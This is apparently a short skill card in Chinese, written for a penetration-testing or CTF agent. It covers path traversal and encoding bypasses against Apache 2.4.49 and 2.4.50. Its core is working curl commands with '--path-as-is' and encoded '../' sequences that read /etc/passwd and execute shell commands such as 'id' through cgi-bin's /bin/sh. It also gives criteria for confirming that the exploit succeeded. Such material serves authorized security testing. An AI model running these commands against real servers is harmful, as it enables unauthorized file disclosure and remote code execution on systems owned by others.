---
name: path-traversal
description: "路径穿越、编码绕过与头隐写读取"
---

# 路径穿越与编码绕过

- **必须加 `--path-as-is`**：不加该参数 `curl` 会在客户端把 `../` 或 `.%2e` 预先归一化导致漏报。
- **按中间件选编码级别**：Apache 2.4.49 用 `.%2e`/`%2e%2e`；2.4.50 用双重编码 `%%32%65%%32%65` 或 `%252e%252e`；注意按序剥离 `Set-Cookie`/`X-` 响应头里的 Hex/Base64 隐蔽路径。

```bash
curl -s --path-as-is "http://<HOST>:<PORT>/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"
curl -s --path-as-is -d "echo Content-Type: text/plain; echo; id" "http://<HOST>:<PORT>/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh"
curl -s -I "http://<HOST>:<PORT>/" | grep -iE 'set-cookie|x-'
```
- **判据**：响应匹配 `/etc/passwd`（`root:.*:0:0:`）或只读命令 `uid=`；仅解码成功未回源验证不算。

